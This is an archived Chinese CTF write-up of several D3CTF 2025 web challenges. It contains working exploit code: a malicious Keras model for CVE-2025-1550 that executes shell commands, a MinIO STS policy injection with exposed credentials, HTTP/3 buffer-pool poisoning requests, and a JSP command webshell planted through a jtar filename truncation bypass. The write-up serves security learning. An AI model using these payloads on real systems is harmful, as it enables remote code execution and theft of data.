---
title: D3CTF 2025 - WriteUp
author: Z3n1th
blog_name: Z3n1th Blog
blog_url: https://z3n1th1.com/
source_url: https://z3n1th1.com/2025/06/d3ctf-2025-writeup
published_at: '2025-06-04'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- Clouds
- MinIO
- CVE-2025-1550
- http3
- jtar
summary: 比赛时候没写出多少,复现居多
license: 版权归原作者所有
content_hash: sha256:bdd12c0841bb633d34717f30f065cf98af7e5f6ee1a575138f1937d5e97fef0b
---

> **原文标题**：D3CTF 2025 - WriteUp
> **作者 / 博客**：Z3n1th（[Z3n1th Blog](https://z3n1th1.com/)）
> **原文链接**：<https://z3n1th1.com/2025/06/d3ctf-2025-writeup>
> **发布日期**：2025-06-04 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

比赛时候没写出多少,复现居多

官方 wp

```
https://github.com/D-3CTF/D3CTF-2025-Official-Writeup
```

## Web

### d3model

首先看看源码

```python
import keras
from flask import Flask, request, jsonify
import os

def is_valid_model(modelname):
    try:
        keras.models.load_model(modelname)
    except Exception as e:
        print(e)
        return False
    return True

app = Flask(__name__)

@app.route('/', methods=['GET'])
def index():
    return open('index.html').read()

@app.route('/upload', methods=['POST'])
def upload_file():
    if 'file' not in request.files:
        return jsonify({'error': 'No file part'}), 400

    file = request.files['file']

    if file.filename == '':
        return jsonify({'error': 'No selected file'}), 400

    MAX_FILE_SIZE = 50 * 1024 * 1024  # 50MB
    file.seek(0, os.SEEK_END)
    file_size = file.tell()
    file.seek(0)

    if file_size > MAX_FILE_SIZE:
        return jsonify({'error': 'File size exceeds 50MB limit'}), 400

    filepath = os.path.join('./', 'test.keras')
    if os.path.exists(filepath):
        os.remove(filepath)
    file.save(filepath)

    if is_valid_model(filepath):
        return jsonify({'message': 'Model is valid'}), 200
    else:

        return jsonify({'error': 'Invalid model file'}), 400

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5001)
```

打开 requirements.txt一看 Keras 版本 < 3.9,直接搜发现 CVE-2025-1550,看到了这篇[文章](https://blog.huntr.com/inside-cve-2025-1550-remote-code-execution-via-keras-models),然后原理的话就是因为构造恶意的 config.json 可以触发 RCE,原理简单来说就是看 `_retrieve_class_or_fn` 函数调用位置然后导入 `os.popen` 然后再在 `process_node` 处调用 `popen`,这里测试发现是不出网无回显,虽然上传会显示说是 invalid,但是其实是写入成功了,这里可以写入到 `index.html`,于是 exp 如下

```python
import zipfile
import json
from keras.models import Sequential
from keras.layers import Dense
import numpy as np
import os

model_name="model.keras"

x_train = np.random.rand(100, 28*28)
y_train = np.random.rand(100)

model = Sequential([Dense(1, activation='linear', input_dim=28*28)])

model.compile(optimizer='adam', loss='mse')
model.fit(x_train, y_train, epochs=5)
model.save(model_name)

with zipfile.ZipFile(model_name,"r") as f:
    config=json.loads(f.read("config.json").decode())

config["config"]["layers"][0]["module"]="keras.models"
config["config"]["layers"][0]["class_name"]="Model"
config["config"]["layers"][0]["config"]={
    "name":"mvlttt",
    "layers":[
        {
            "name":"mvlttt",
            "class_name":"function",
            "config":"Popen",
            "module": "subprocess",
            "inbound_nodes":[{"args":[["echo $(env) >> index.html","kwargs":{"bufsize":-1}}]
        }],
            "input_layers":[["mvlttt", 0, 0]],
            "output_layers":[["mvlttt", 0, 0]]
        }

with zipfile.ZipFile(model_name, 'r') as zip_read:
    with zipfile.ZipFile(f"tmp.{model_name}", 'w') as zip_write:
        for item in zip_read.infolist():
            if item.filename != "config.json":
                zip_write.writestr(item, zip_read.read(item.filename))

os.remove(model_name)
os.rename(f"tmp.{model_name}",model_name)

with zipfile.ZipFile(model_name,"a") as zf:
        zf.writestr("config.json",json.dumps(config))

print("[+] Malicious model ready")
```

### d3invitation

给了一个 Minio 的服务和一个 web 服务,这个 web 服务可以通过上传图片和输入 id 生成一个邀请函,然后看路由和返回的就知道这里会返回 STS

![image.png](./images/01.webp)

然后简单测试完发现工作流程其实就是生成 STS,然后用该 STS 往 s3 里面上传图片,然后生成邀请函时使用这个 STS 临时凭证读取图片,这里我们可以看返回的 `session_token` 其实是 jwt,然后去解密可以看到有`sessionPolicy`

![image.png](./images/02.webp)

然后解密 base64 后能看到这是生成 STS 临时凭证时使用的 policy 并且仔细观察可以发现这个 policy 应该是依据上传图片的文件名 `object_name` 动态生成的

![image.png](./images/03.webp)

然后测试了一下证实了我的想法,然后这里 `object_name` 存在注入,于是我们可以构造一个特殊的 `object_name` 来注入拿到对 MinIO 拥有所有权限的 STS

![image.png](./images/04.webp)

然后就可以拿这个去接管了 bucket 了,这里用 minio 官方提供的 S3 兼容命令行工具 [mc](https://github.com/minio/mc)

```bash
export MC_HOST_<ALIAS>="http://<ACCESS_KEY>:<SECRET_KEY>:<SESSION_TOKEN>@<HOST>:<PORT>"

export MC_HOST_d3ctf="http://RA3Z0LKZRYN2PXAXM5SP:MBb6vvXp8Lo7TgUJCavVtmal+d8i3k8N3ots8lNi:eyJhbGciOiJIUzUxMiIsInR5cCI6IkpXVCJ9.eyJhY2Nlc3NLZXkiOiJSQTNaMExLWlJZTjJQWEFYTTVTUCIsImV4cCI6MTc0ODk2MTk0MCwicGFyZW50IjoiQjlNMzIwUVhIRDM4V1VSMk1JWTMiLCJzZXNzaW9uUG9saWN5IjoiZXlKV1pYSnphVzl1SWpvaU1qQXhNaTB4TUMweE55SXNJbE4wWVhSbGJXVnVkQ0k2VzNzaVJXWm1aV04wSWpvaVFXeHNiM2NpTENKQlkzUnBiMjRpT2xzaWN6TTZSMlYwVDJKcVpXTjBJaXdpY3pNNlVIVjBUMkpxWldOMElsMHNJbEpsYzI5MWNtTmxJanBiSW1GeWJqcGhkM002Y3pNNk9qcGtNMmx1ZG1sMFlYUnBiMjR2S2lKZGZTeDdJa1ZtWm1WamRDSTZJa0ZzYkc5M0lpd2lRV04wYVc5dUlqcGJJbk16T2lvaVhTd2lVbVZ6YjNWeVkyVWlPbHNpWVhKdU9tRjNjenB6TXpvNk9pb2lYWDFkZlE9PSJ9.UsbP2E4V00f-P7i4bv28wgSsPpsCArOWpRTeEVikM5ajQ24gieAKtIMrCzoTCaT6UdigaaOIs5R8UADgAktwHw@35.241.98.126:30727"

mc ls d3ctf
mc ls d3ctf/flag
mc cat d3ctf/flag/flag
```

![image.png](./images/05.webp)

### tidy quic

下载源码查看发现是由 go 编写的 http3 协议的题目,首先看看源码

```go
package main

import (
	"bytes"
	"errors"
	"github.com/libp2p/go-buffer-pool"
	"github.com/quic-go/quic-go/http3"
	"io"
	"log"
	"net/http"
)

var p pool.BufferPool
var ErrWAF = errors.New("WAF")

func main() {
	go func() {
		err := http.ListenAndServeTLS(":8088", "./server.crt", "./server.key", &mux{})
		log.Fatalln(err)
	}()
	go func() {
		err := http3.ListenAndServeQUIC(":8088", "./server.crt", "./server.key", &mux{})
		log.Fatalln(err)
	}()
	select {}
}

type mux struct {
}

func (*mux) ServeHTTP(w http.ResponseWriter, r *http.Request) {
	if r.Method == http.MethodGet {
		_, _ = w.Write([]byte("Hello D^3CTF 2025,I'm tidy quic in web."))
		return
	}
	if r.Method != http.MethodPost {
		w.WriteHeader(400)
		return
	}

	var buf []byte
	length := int(r.ContentLength)
	if length == -1 {
		var err error
		buf, err = io.ReadAll(textInterrupterWrap(r.Body))
		if err != nil {
			if errors.Is(err, ErrWAF) {
				w.WriteHeader(400)
				_, _ = w.Write([]byte("WAF"))
			} else {
				w.WriteHeader(500)
				_, _ = w.Write([]byte("error"))
			}
			return
		}
	} else {
		buf = p.Get(length)
		defer p.Put(buf)
		rd := textInterrupterWrap(r.Body)
		i := 0
		for {
			n, err := rd.Read(buf[i:])
			if err != nil {
				if errors.Is(err, io.EOF) {
					break
				} else if errors.Is(err, ErrWAF) {
					w.WriteHeader(400)
					_, _ = w.Write([]byte("WAF"))
					return
				} else {
					w.WriteHeader(500)
					_, _ = w.Write([]byte("error"))
					return
				}
			}
			i += n
		}
	}
	if !bytes.HasPrefix(buf, []byte("I want")) {
		_, _ = w.Write([]byte("Sorry I'm not clear what you want."))
		return
	}
	item := bytes.TrimSpace(bytes.TrimPrefix(buf, []byte("I want")))
	if bytes.Equal(item, []byte("flag")) {
		_, _ = w.Write([]byte("flfag{test}"))
	} else {
		_, _ = w.Write(item)
	}
}

type wrap struct {
	io.ReadCloser
	ban []byte
	idx int
}

func (w *wrap) Read(p []byte) (int, error) {
	n, err := w.ReadCloser.Read(p)
	if err != nil && !errors.Is(err, io.EOF) {
		return n, err
	}
	for i := 0; i < n; i++ {
		if p[i] == w.ban[w.idx] {
			w.idx++
			if w.idx == len(w.ban) {
				return n, ErrWAF
			}
		} else {
			w.idx = 0
		}
	}
	return n, err
}

func textInterrupterWrap(rc io.ReadCloser) io.ReadCloser {
	return &wrap{
		rc, []byte("flag"), 0,
	}
}
```

这里首先主要看在定义全局变量处定义了一个 `var p pool.BufferPool` 的一个缓冲池,然后测试能发现说在每次的 HTTP 通信时每次读取的 body 长度取决于 `Content-Length` 字段而非实际长度(看官方 wp 说是因为 quic-go 和 Golang 实现的 http.Request 结构体实现的差异),其实在 http3 中并非使用 `Content-Length` 的 header 来指定准确的内容长度

这里攻击思路主要是:因为代码上下文也没有对已写入数据的 buf 缓冲区进行重置清零的操作,然后我们可以实现缓存污染,然后关于 pool 中的数据和新输入的数据的如何进行覆盖的详情请看下图

![Untitled-2024-11-19-1922.png](./images/06.webp)

所以为了满足条件我们只需要第一次发 11 字节,然后只需要后四位为 flag 就行,然后用第二次发数据去污染前 7 个字节

```
a bcde flag

i want
1234567
```

exp 如下(主包不懂为什么 go 的脚本写就是拿不到 flag 可能是 module 的底层代码实现不同)

```bash
curl -X POST https://35.241.98.126:32018 -d "a bcde flag" -v -k --http3 -H "Content-Length: 11"

curl -X POST https://35.241.98.126:32018 -d "I want" -v -k --http3 -H "Content-Length: 11"
#实测最多能写到"I want fla"
```

![image.png](./images/07.webp)

建议复现的时候加个 `-v` 能看的更详细(这里因为不能长截图就懒得加了),如果想看具体调试的看看瓜皮的[文章](https://gsbp0.github.io/post/d3ctf2025/),感谢瓜皮的指点

### d3jtar

下载完发现是一个 war 包,然后我是直接把 war 包解压然后改一改 `project structure` 和加了个 tomcat 的本地 server 然后直接运行了,然后看源码发现只有一个 controller

```java
//
// Source code recreated from a .class file by IntelliJ IDEA
// (powered by FernFlower decompiler)
//

package d3.example.controller;

import d3.example.utils.BackUp;
import d3.example.utils.Upload;
import java.io.File;
import java.io.IOException;
import java.nio.file.Paths;
import java.util.Arrays;
import java.util.HashSet;
import java.util.Objects;
import java.util.Set;
import javax.servlet.http.HttpServletRequest;
import org.springframework.stereotype.Controller;
import org.springframework.web.bind.annotation.GetMapping;
import org.springframework.web.bind.annotation.PostMapping;
import org.springframework.web.bind.annotation.RequestParam;
import org.springframework.web.bind.annotation.ResponseBody;
import org.springframework.web.multipart.MultipartFile;
import org.springframework.web.servlet.ModelAndView;

@Controller
public class MainController {
    @GetMapping({"/view"})
    public ModelAndView view(@RequestParam String page, HttpServletRequest request) {
        if (page.matches("^[a-zA-Z0-9-]+$")) {
            String viewPath = "/WEB-INF/views/" + page + ".jsp";
            String realPath = request.getServletContext().getRealPath(viewPath);
            File jspFile = new File(realPath);
            if (realPath != null && jspFile.exists()) {
                return new ModelAndView(page);
            }
        }

        ModelAndView mav = new ModelAndView("Error");
        mav.addObject("message", "The file don't exist.");
        return mav;
    }

    @PostMapping({"/Upload"})
    @ResponseBody
    public String UploadController(@RequestParam MultipartFile file) {
        try {
            String uploadDir = "webapps/ROOT/WEB-INF/views";
            Set<String> blackList = new HashSet(Arrays.asList("jsp", "jspx", "jspf", "jspa", "jsw", "jsv", "jtml", "jhtml", "sh", "xml", "war", "jar"));
            String filePath = Upload.secureUpload(file, uploadDir, blackList);
            return "Upload Success: " + filePath;
        } catch (Upload.UploadException e) {
            return "The file is forbidden: " + e;
        }
    }

    @PostMapping({"/BackUp"})
    @ResponseBody
    public String BackUpController(@RequestParam String op) {
        if (Objects.equals(op, "tar")) {
            try {
                BackUp.tarDirectory(Paths.get("backup.tar"), Paths.get("webapps/ROOT/WEB-INF/views"));
                return "Success !";
            } catch (IOException var3) {
                return "Failure : tar Error";
            }
        } else if (Objects.equals(op, "untar")) {
            try {
                BackUp.untar(Paths.get("webapps/ROOT/WEB-INF/views"), Paths.get("backup.tar"));
                return "Success !";
            } catch (IOException var4) {
                return "Failure : untar Error";
            }
        } else {
            return "Failure : option Error";
        }
    }
}
```

就三个路由, `/view` 的路由只能查看 jsp 文件, `/Upload` 路由有一些 blacklist, `/BackUp` 路由会使用 jtar 这个组件来对 `webapps/ROOT/WEB-INF/views` 目录下的文件打包成tar 格式的压缩包或者解压

题外话:这里看到瓜皮跟我说没写出来也是这个原因

![image.png](./images/08.webp)

然后回到 `/Upload` 路由发现限制几乎不大可能能绕过,然后加上题目名,然后就去关注 jtar 的组件和源码,打包的流程为对每个 Entry 实例(存放相关信息)用 `putNextEntry` 方法将实例化好的Entry 对象放进 Stream 中然后写进文件中,然后我们去跟进一下 `writeEntryHeader` 方法

![image.png](./images/09.webp)

然后我们再去跟进一下 `getNameBytes` 方法(这里会获取文件名的 bytes)

![image.png](./images/10.webp)

然后就能找到漏洞点了,这里存在一个强制转换

![image.png](./images/11.webp)

```java
public static int getNameBytes(StringBuffer name, byte[] buf, int offset, int length) {
    int i;
    for(i = 0; i < length && i < name.length(); ++i) {
        buf[offset + i] = (byte)name.charAt(i);
    }

    while(i < length) {
        buf[offset + i] = 0;
        ++i;
    }

    return offset + length;
}
```

`buf[offset + i] = (byte)name.charAt(i);` 这一行将 char 强制转换为 byte,由于 Java 中 char 是 16 位的 Unicode 字符(0-65535),而 byte 是有符号的 8 位整数（-128-127）,强制转换时会截断高 8 位，仅保留低 8 位,所以这里我们只需要找到超出 byte 范围的 Unicode 值，它被转换成 byte 后就会变成指定的 ASCII 值(如 char 的值为 257 时强制转换为 byte 就是为 1,即 ascii 码为 1)

这里贴一下用来转换的代码

```java
public class ByteBypassFinder {
    public static void main(String[] args) {
        int targetByte = 106; // 'j'的ASCII码

        System.out.println("Chars where (byte)char == " + targetByte + ":");
        for (int i = 0; i <= Character.MAX_VALUE; i++) { // char范围0~65535
            char c = (char) i;
            byte b = (byte) c;
            if (b == targetByte) {
                System.out.printf("U+%04X '%c' (int %d) -> byte %d\n", i, c, i, b);
            }
        }
    }
}
```

![image.png](./images/12.webp)

![image.png](./images/13.webp)

然后这里需要进行一轮 tar 和 untar 就是 backup 和 restore 就行了

```
<%@ page import="java.util.*, java.io.*" %>
<%
if (request.getParameter("cmd") != null) {
    Process p = Runtime.getRuntime().exec(request.getParameter("cmd"));
    BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()));
    String line;
    while ((line = br.readLine()) != null) {
        out.println(line + "<br>");
    }
}
%>
<h1>Webshell Active</h1>
<form method="GET">
    <input type="text" name="cmd" size="80">
    <input type="submit" value="Execute">
</form>
```

![image.png](./images/14.webp)
